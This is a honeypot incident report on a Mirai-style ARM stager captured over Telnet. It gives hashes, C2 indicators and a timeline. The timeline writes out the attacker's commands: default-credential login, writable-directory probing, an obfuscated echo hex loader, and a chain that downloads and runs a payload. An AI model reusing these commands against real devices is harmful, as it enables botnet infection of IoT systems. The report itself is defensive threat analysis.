# AEGIS // SENTINEL — Technical Report: First Complete IoT Deploy (`IPCAM-04`)

> [!IMPORTANT]
> First end-to-end capture of an **ARMv7l ELF stager** on the Telnet service (`:23`) of the sensor `<IP-SENSORE>`, delivered entirely via an **inline hex echo-loader** after passing all anti-honeypot checks.

---

## 1. Executive Summary

| Field | Value |
|---|---|
| **Date / Time (UTC)** | `2026-12-02 21:47:12Z` (1st drop) · `2026-12-02 22:02:19Z` (2nd, identical drop) |
| **Sensor / Target** | `<IP-SENSORE>:23` (`IPCAM-04`, BusyBox ARMv7l profile) |
| **Source IP** | `183.109.238.204` (`AS4766 Korea Telecom`, Gunsan, KR) |
| **Credentials used** | `admin` / `admin` |
| **Canary Tag** | `HISILICON` (7th canary identified, consistent with `HiSilicon-RTSP/2.1`) |
| **Delivery technique** | Inline hex echo-loader (`echo -n${MONITOR}e '\x...' >> .d`, 21 chunks) |
| **Family / Role** | **Mirai-style ARM ELF echo-loader stager** |
| **Capture status** | Binary fully reconstructed (`1300` bytes, 2 bit-identical copies) |

---

## 2. Static Analysis of the Sample (`captured_d.elf`)

Reconstructed file: `captured_d.elf`  
Raw session log: `chmod_session.jsonl`

### Cryptographic hashes
- **SHA-256**: `4174a452a465c4104c895d326cc6b2f31f3706b6ba5272c4baea2063802624f6`
- **SHA-1**: `a9e9978cdde3961f4e12313f39f2867b5fbe64fa`
- **MD5**: `91a5f6210cb1ef1be9eb158f8cc41b5a`
- **VirusTotal**: https://www.virustotal.com/gui/file/4174a452a465c4104c895d326cc6b2f31f3706b6ba5272c4baea2063802624f6
- **Threat Intel**: already listed on **MalwareBazaar** and **AbuseIPDB** as *ELF ARM echo-loader stager* (Mirai family).

### ELF header and sections (`readelf -h -S`)
| Property | Value |
|---|---|
| **Magic** | `7f 45 4c 46 01 01 01 00` (`ELF32`, Little Endian, SYSV) |
| **Type / Architecture** | `EXEC` · `ARM` (EABI4, statically linked, stripped) |
| **Total size** | `1300` bytes |
| **Entry point** | `0x8288` |
| **`.text` section** | `736` bytes (`0x2e0`) at offset `0xc0` (`AX`) |
| **`.got` / `.data` section** | `16` bytes / `4` bytes (`WA`) |
| **ASCII strings** | Standard ELF metadata only (`aeabi`, `.shstrtab`, `.text`, `.tbss`, `.got`, `.data`, `.ARM.attributes`) |

> [!NOTE]
> The extremely small size (`1.3 KB`, `736`-byte `.text`) confirms that `.d` is not the final agent but a **minimal stager/downloader**: run as `./.d > .f`, it downloads the main binary to stdout redirected into `.f`, which is then launched with the argument `telnet`.

### Static Reverse Engineering (`.text` + `.data`)

From the analysis of the ARM disassembly (`0x81b8–0x8288`) and the `.data` section (`0x103b0`):

| Extracted indicator | Value | Offset / ARM instruction |
|---|---|---|
| **C2 / Payload Server IP** | **`101.53.134.34`** | `.data` at `0x103b0` (`65 35 86 22`), loaded via `ldr r3, [pc, #0xa4]` → `0x8280` (`0x103b0`) → `sin_addr` |
| **TCP port** | **`2345`** | Literal pool at `0x8284` (`09 29`, big-endian = `0x0929`), written to `sin_port` (`[sp, #0x86]`) |
| **C2 ASN / Geolocation** | **`AS132420 E2E NETWORKS`** | Delhi, India (`IN`) |
| **Stager protocol** | **Mirai `dlr` (raw TCP)** | 1) `socket(AF_INET=2, SOCK_STREAM=1, 0)` → `connect(101.53.134.34:2345)`<br/>2) `write(sock, 0x04, 1)` (architecture ID `4` = ARMv7l)<br/>3) Loop `read(sock, buf, 128)` → `write(1, buf, n)` (writes the final payload to stdout `> .f`)<br/>4) `close(sock)` → `exit(5)` |

---

## 3. Captured Attack Chain (Timeline)

```mermaid
flowchart LR
    A["Auth admin/admin"] --> B["Shell Probe<br/>sh, ping; sh"]
    B --> C["Canary & Arch<br/>busybox HISILICON<br/>cat /proc/self/exe"]
    C --> D["Writable Dir Hunt<br/>12 dir probes -> /root"]
    D --> E["CPU Check<br/>cat /proc/cpuinfo"]
    E --> F["Inline Hex Drop<br/>21 chunk -> .d (1300B)"]
    F --> G["Stage & Exec<br/>chmod 777 .d; ./.d > .f<br/>./.f telnet; rm -rf .d"]
```

### Details of the 6 phases (1st session, duration ~14 seconds)
1. **Access and shell discovery (`21:47:12Z–21:47:14Z`)**: `admin/admin` login, then `sh`, `shell`, `enable`, `system`, `ping; sh` sent to check the `;` separator and the BusyBox banner.
2. **BusyBox and real-binary fingerprinting (`21:47:14Z–21:47:15Z`)**: `/bin/busybox HISILICON` (canary) followed by `/bin/busybox cat /proc/self/exe || cat /proc/self/exe` (passed thanks to the `/proc/self/exe` fix + `||` short-circuit).
3. **Reconnection and writable-directory hunt (`21:47:15Z–21:47:18Z`)**: new session immediately from the same IP; sequential probe of 12 directories (`/var`, `/var/tmp`, `/var/run`, `/dev`, `/dev/shm`, `/data`, `/etc`, `/mnt`, `/usr`, `/boot`, `/home`, `/root`) via `><dir>/.f && chmod 777 ... && cd <dir>/`, ending in `/root/`.
4. **Architecture check (`21:47:19Z`)**: `/bin/busybox cat /proc/cpuinfo || cat /proc/cpuinfo` → ARMv7l CPU detected.
5. **Inline binary upload (`21:47:20Z–21:47:26Z`)**: 21 `echo -n${MONITOR}e '\x...' >> .d` commands (a flag obfuscation technique using the undefined environment variable `${MONITOR}` → `-ne`) to write the exact `1300` bytes of `.d`.
6. **Execution and cleanup (`21:47:26Z`)**: `/bin/busybox chmod 777 .d; ./.d > .f; /bin/busybox chmod 777 .f; ./.f telnet; rm -rf .d`. The whole sequence was repeated identically 15 minutes later (`22:02:19Z–22:02:34Z`).

---

## 4. Impact on the Sensor and Improvements Introduced

- **Telnet deploy rate**: rose to **12.5%** (from the previous 6.7%) right after the `cat /proc`, `/proc/self/exe` and shell metacharacter fixes.
- **Automatic quarantine active** in `iot.js`:
  - Future drops via **`echo_hex`** (even with `${VAR}` obfuscation) and via **`wget`/`ftpget`** (HTTP/HTTPS) are automatically saved to `/var/lib/aegis/samples/` with **`0400` read-only** permissions (`50MB` limit, `10s` timeout, SSRF block).
  - Each sample is recorded in `/var/lib/aegis/downloads.jsonl` with `sha256`, `magic` bytes, architecture (`ELF ARM` / `ELF x86` / `ELF MIPS` / `Script` / `PE`) and path.
- **Digest updated** in `aegis-digest.js` with the `Samples captured (24h)` metric and the unique-hash count.
